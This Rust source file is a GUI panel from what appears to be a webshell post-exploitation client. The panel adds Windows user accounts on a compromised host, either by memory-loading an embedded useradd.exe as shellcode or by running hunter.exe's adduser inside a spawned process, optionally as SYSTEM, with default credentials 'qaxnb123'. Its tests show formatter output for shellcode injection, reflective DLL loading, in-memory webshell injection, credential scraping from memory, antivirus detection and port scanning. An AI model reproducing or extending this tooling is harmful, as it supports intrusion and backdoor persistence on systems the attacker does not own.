//! Auto-split tool panel from the monolithic post_ex module.

use super::*;

struct UseraddState {
    user: String,
    spawn_to: String,
    read_wait_ms: u32,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_label: String,
}

impl Default for UseraddState {
    fn default() -> Self {
        Self {
            user: "qaxnb123 qaxnb123".to_string(),
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            read_wait_ms: 15000,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_label: String::new(),
        }
    }
}

pub fn render_useradd(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::Useradd);

    let mut do_add1 = false;
    let mut do_add2 = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let label = st.pending_label.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_spawn_tool_console(&label, &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("useradd 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("useradd · 添加用户")
                    .monospace()
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
            );
            status_badge(ui, &palette, "Add1 / Add2", BadgeTone::Info);
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 useradd 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            let loading = st.pending.is_some();
            let can_run = !st.user.trim().is_empty();
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "用户/密码:");
                form_input(ui, &mut st.user, 280.0, "用户名 密码，如 qaxnb123 qaxnb123");
                let add1 = ui
                    .add_enabled_ui(!loading && can_run, |ui| {
                        ghost_button(ui, &palette, "Add1 · useradd.exe", false)
                    })
                    .inner
                    .on_hover_text("通过内置 useradd.exe (x64 原生 PE 内存加载) 添加用户")
                    .on_disabled_hover_text("请填写用户名和密码");
                if add1.clicked() {
                    do_add1 = true;
                }
                let add2 = ui
                    .add_enabled_ui(!loading && can_run, |ui| {
                        ghost_button(ui, &palette, "Add2 · hunter adduser", false)
                    })
                    .inner
                    .on_hover_text("通过内置 hunter.exe 的 adduser 命令添加用户")
                    .on_disabled_hover_text("请填写用户名和密码");
                if add2.clicked() {
                    do_add2 = true;
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "宿主进程:");
                form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                form_label(ui, &palette, "等待(ms):");
                ui.add(
                    egui::DragValue::new(&mut st.read_wait_ms)
                        .range(1000..=MAX_SHELLCODE_WAIT_MS)
                        .suffix(" ms"),
                );
            });
            ui.label(
                RichText::new(
                    "说明: 用户添加两个内置方法——Add1 通过内置 useradd.exe (x64 原生 PE 转内存加载) 添加用户；Add2 通过内置 hunter.exe 的 adduser 命令添加用户。参数格式“用户名 密码”（空格分隔）；需要 Windows x64 目标，若“全局 SYSTEM 上下文”已启用则宿主进程以 SYSTEM 启动。",
                )
                .size(metrics::FONT_XS)
                .color(palette.text_muted),
            );
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<UseraddState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("useradd_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<UseraddState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_add1 || do_add2 {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        if st.pending.is_none() {
            let user_args = st.user.trim().to_string();
            if user_args.is_empty() {
                st.error = Some("请填写用户名和密码（格式：用户名 密码）".to_string());
            } else {
                let host = st.spawn_to.trim().to_string();
                let host = if host.is_empty() {
                    DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
                } else {
                    host
                };
                let (label, args) = if do_add1 {
                    (
                        "useradd Add1 · useradd.exe",
                        spawn_pe_args(
                            USERADD_BYTES,
                            &format!("{host} {user_args}"),
                            st.read_wait_ms,
                            true,
                        ),
                    )
                } else {
                    (
                        "useradd Add2 · hunter adduser",
                        spawn_assembly_args(
                            HUNTER_BYTES,
                            &format!("adduser {user_args}"),
                            &host,
                            st.read_wait_ms,
                            true,
                        ),
                    )
                };
                st.error = None;
                st.pending_label = label.to_string();
                st.last_meta = Some(label.to_string());
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "shellcode",
                    build_module_params("run", args),
                ));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn format_json_value_formats_object_and_array_and_rejects_invalid() {
        let mut obj = r#"{"ok":true,"mode":"spawn"}"#.to_string();
        let mut err = Some("old".to_string());
        assert!(format_json_value_in_place(&mut obj, &mut err));
        assert!(err.is_none());
        assert!(obj.contains('\n'));
        assert!(obj.contains("\"mode\": \"spawn\""));

        let mut arr = r#"[1,2,3]"#.to_string();
        assert!(format_json_value_in_place(&mut arr, &mut err));
        assert!(err.is_none());
        assert!(arr.contains("  1,"));

        let mut bad = "{oops".to_string();
        assert!(!format_json_value_in_place(&mut bad, &mut err));
        assert_eq!(bad, "{oops");
        assert!(err.as_deref().unwrap_or("").contains("JSON 解析失败"));

        let mut empty = "   ".to_string();
        assert!(!format_json_value_in_place(&mut empty, &mut err));
        assert!(err.as_deref().unwrap_or("").contains("结果为空"));
    }

    #[test]
    fn console_formatter_renders_shellcode_success_failure_and_info() {
        let ok = json!({
            "success": true,
            "module": "shellcode",
            "mode": "spawn",
            "shellcodeSize": 1234,
            "convertedFrom": "pe",
            "convertLog": "[+] mapped\n[+] reloc ok",
            "excuteFile": "C:\\Windows\\System32\\rundll32.exe",
            "readWaitTime": 3000,
            "terminate": true,
            "output": "hello from shellcode\nsecond line"
        });
        let text = format_console_result("shellcode", &ok);
        assert!(text.starts_with("[+] shellcode · spawn 执行成功\n"));
        assert!(text.contains("    shellcodeSize: 1234\n"));
        assert!(text.contains("    convertedFrom: pe\n"));
        assert!(text.contains("[convertLog]\n[+] mapped\n[+] reloc ok\n"));
        assert!(text.contains("[output]\nhello from shellcode\nsecond line\n"));

        let fail = json!({
            "success": false,
            "module": "shellcode",
            "mode": "pid",
            "error": {"code": "SHELLCODE_ERROR", "message": "inject failed"}
        });
        let text = format_console_result("shellcode", &fail);
        assert!(text.starts_with("[!] shellcode · pid 执行失败\n"));
        assert!(text.contains("[error]\nSHELLCODE_ERROR: inject failed\n"));
        assert!(!text.contains("[output]"));

        let info = json!({
            "success": true,
            "module": "shellcode",
            "supported": true,
            "nativeLoaded": true,
            "arch": "x64",
            "padLength": 533504,
            "supportsPeToShellcode": true,
            "supportsDotnetToShellcode": true,
            "assets": ["wsnext_native_x64.dll", "stub64.bin"]
        });
        let text = format_console_result("shellcode", &info);
        assert!(text.starts_with("[+] 模块加载成功 · shellcode\n"));
        assert!(text.contains("    supported: true\n"));
        assert!(text.contains("    nativeLoaded: true\n"));
        assert!(text.contains("    arch: x64\n"));
        assert!(text.contains("    assets: wsnext_native_x64.dll, stub64.bin\n"));
        assert!(!text.contains("[reason]"));

        let info_fail = json!({
            "success": true,
            "module": "shellcode",
            "supported": false,
            "nativeLoaded": false,
            "reason": "native shellcode helper requires Windows x64 JVM"
        });
        let text = format_console_result("shellcode", &info_fail);
        assert!(text.starts_with("[!] 模块加载失败 · shellcode\n"));
        assert!(text.contains("[reason]\nnative shellcode helper requires Windows x64 JVM\n"));
    }

    #[test]
    fn console_formatter_renders_bof_reflective_and_memoryspider() {
        let bof = json!({
            "success": true,
            "functionName": "go",
            "coffSize": 640,
            "exitCode": 0,
            "output": "BOF ran: hello\n"
        });
        let text = format_console_result("bof", &bof);
        assert!(text.starts_with("[+] bof · go 执行成功\n"));
        assert!(text.contains("    exitCode: 0\n"));
        assert!(text.contains("[output]\nBOF ran: hello\n"));

        let bof_fail = json!({
            "success": false,
            "functionName": "go",
            "error": {"code": "BOF_ERROR", "message": "entry not found"}
        });
        let text = format_console_result("bof", &bof_fail);
        assert!(text.starts_with("[!] bof · go 执行失败\n"));
        assert!(text.contains("[error]\nBOF_ERROR: entry not found\n"));

        let rdll = json!({
            "success": true,
            "dllSize": 9000,
            "exportName": "ReflectiveLoader",
            "signature": "string_string_cdecl",
            "log": "loaded ok",
            "returnText": "loaded ok"
        });
        let text = format_console_result("reflective_dll", &rdll);
        assert!(text.starts_with("[+] reflective_dll · ReflectiveLoader 执行成功\n"));
        assert!(text.contains("    dllSize: 9000\n"));
        assert!(text.contains("[output]\nloaded ok\n"));
        assert!(!text.contains("[log]"));

        let spider = json!({
            "success": true,
            "mode": "fast",
            "totalFound": 2,
            "scanDurationMs": 12,
            "error": "",
            "categories": [
                {"name": "database", "items": [{"key": "jdbc.url", "value": "jdbc:mysql://x"}]}
            ],
            "strings": [{"key": "user.name", "value": "root"}]
        });
        let text = format_console_result("memoryspider", &spider);
        assert!(text.starts_with("[+] memoryspider · scan 完成\n"));
        assert!(text.contains("[database] (1)\n  jdbc.url = jdbc:mysql://x\n"));
        assert!(text.contains("[strings] (1)\n  user.name = root\n"));
        assert!(!text.contains("[error]"));
    }

    #[test]
    fn console_formatter_renders_memshell_and_generic_results() {
        let list = json!({
            "success": true,
            "filterName": "wsnext_ms",
            "contexts": [
                {"path": "/app", "injected": true},
                {"path": "/", "injected": false}
            ]
        });
        let text = format_console_result("memshell", &list);
        assert!(text.starts_with("[+] memshell · list 完成\n"));
        assert!(text.contains("    filterName: wsnext_ms\n"));
        assert!(text.contains("[contexts] (2)\n  /app  [已注入]\n  /  [未注入]\n"));

        let inject_fail = json!({
            "success": false,
            "filterName": "x",
            "injected": [],
            "skipped": [],
            "failed": ["/app: boom"],
            "error": "injection failed on all contexts"
        });
        let text = format_console_result("memshell", &inject_fail);
        assert!(text.starts_with("[!] memshell · inject 失败\n"));
        assert!(text.contains("[failed] (1)\n  /app: boom\n"));
        assert!(text.contains("[error]\ninjection failed on all contexts\n"));

        let generic = json!({"success": true, "module": "info", "props": {"a": "b"}});
        let text = format_console_result("unknown", &generic);
        assert!(text.starts_with("[+] 执行成功\n"));
        assert!(text.contains("    module: info\n"));
        assert!(text.contains("[raw]"));
    }
    #[test]
    fn console_formatter_renders_java_tool_modules() {
        let props = json!({"success": true, "properties": {"java.version": "1.8.0_431", "os.name": "Windows 11"}});
        let text = format_console_result("info", &props);
        assert!(text.starts_with("[+] info · props 完成\n"));
        assert!(text.contains("  java.version = 1.8.0_431\n"));
        assert!(text.contains("  os.name = Windows 11\n"));

        let basic = json!({"success": true, "hostName": "web1", "userName": "tomcat", "osVersion": "Windows 11", "javaVersion": "1.8", "arch": "64", "processId": "123", "env": {"A": "1", "B": "2"}, "systemProperties": {"x": "y"}, "ips": ["10.0.0.5"]});
        let text = format_console_result("info", &basic);
        assert!(text.starts_with("[+] info · basic 完成\n"));
        assert!(text.contains("    hostName: web1\n"));
        assert!(text.contains("    ips: 10.0.0.5\n"));
        assert!(text.contains("    env: 2 项"));
        assert!(text.contains("    systemProperties: 1 项"));

        let screen = json!({"success": true, "format": "png", "width": 1920, "height": 1080, "size": 50000, "imageBase64": "AAAA"});
        let text = format_console_result("screen", &screen);
        assert!(text.starts_with("[+] screen · capture 成功\n"));
        assert!(text.contains("    width: 1920\n"));
        assert!(text.contains("    image: PNG 已返回"));
        assert!(!text.contains("AAAA"));

        let load = json!({"success": true, "action": "load", "loaderId": "default", "className": "demo.Greeter", "bytes": 100, "methods": ["run", "main"]});
        let text = format_console_result("classloader", &load);
        assert!(text.starts_with("[+] classloader · load demo.Greeter 成功\n"));
        assert!(text.contains("    methods: run, main\n"));

        let inv = json!({"success": true, "action": "invoke", "loaderId": "default", "className": "demo.Greeter", "method": "run", "output": "hi\n", "returnType": "java.lang.String", "resultText": "ok"});
        let text = format_console_result("classloader", &inv);
        assert!(text.starts_with("[+] classloader · demo.Greeter.run 成功\n"));
        assert!(text.contains("[output]\nhi\n"));
        assert!(text.contains("[result]\nok\n"));

        let jvm = json!({"success": true, "processes": [{"pid": "100", "name": "wsnext", "state": "running", "isCurrent": true}, {"pid": "200", "name": "app", "mainClass": "com.Main", "state": "running", "isolatedProcessId": "jvm1"}], "count": 2});
        let text = format_console_result("jvm_process", &jvm);
        assert!(text.starts_with("[+] jvm_process · list 完成\n"));
        assert!(text.contains("wsnext  [当前 JVM · running]"));
        assert!(text.contains("app  [子进程 jvm1 · running]"));

        let start = json!({"success": true, "isolatedProcessId": "jvm2", "pid": "300", "command": "java -cp /tmp A", "running": true});
        let text = format_console_result("jvm_process", &start);
        assert!(text.starts_with("[+] jvm_process · start 完成\n"));
        assert!(text.contains("    isolatedProcessId: jvm2\n"));
        assert!(text.contains("    command: java -cp /tmp A\n"));

        let av = json!({"success": true, "count": 1, "detected": [{"pid": "10", "process": "360tray.exe", "product": "360安全卫士", "match": "360tray.exe"}]});
        let text = format_console_result("avscan", &av);
        assert!(text.starts_with("[+] avscan · scan 完成\n"));
        assert!(text.contains("360tray.exe"));
        assert!(text.contains("360安全卫士"));

        let cr = json!({"success": true, "exitCode": 0, "output": "hello\n", "result": "hello\n"});
        let text = format_console_result("coderunner", &cr);
        assert!(text.starts_with("[+] coderunner 执行成功\n"));
        assert!(text.contains("[output]\nhello\n"));
        assert!(!text.contains("[result]"));

        let ps = json!({"success": true, "hosts": ["127.0.0.1"], "portCount": 2, "probes": 2, "openCount": 1, "results": [{"host": "127.0.0.1", "port": 80, "latencyMs": 3}]});
        let text = format_console_result("portscan", &ps);
        assert!(text.starts_with("[+] portscan · scan 完成\n"));
        assert!(text.contains("  127.0.0.1:80  (3 ms)\n"));

        let zp = json!({"success": true, "archive": "/tmp/a.zip", "entries": [{"name": "a.txt", "size": 12}, {"name": "b.txt", "size": 34}]});
        let text = format_console_result("zip", &zp);
        assert!(text.starts_with("[+] zip 执行成功\n"));
        assert!(text.contains("[entries] (2)"));
        assert!(text.contains("a.txt"));
    }
}
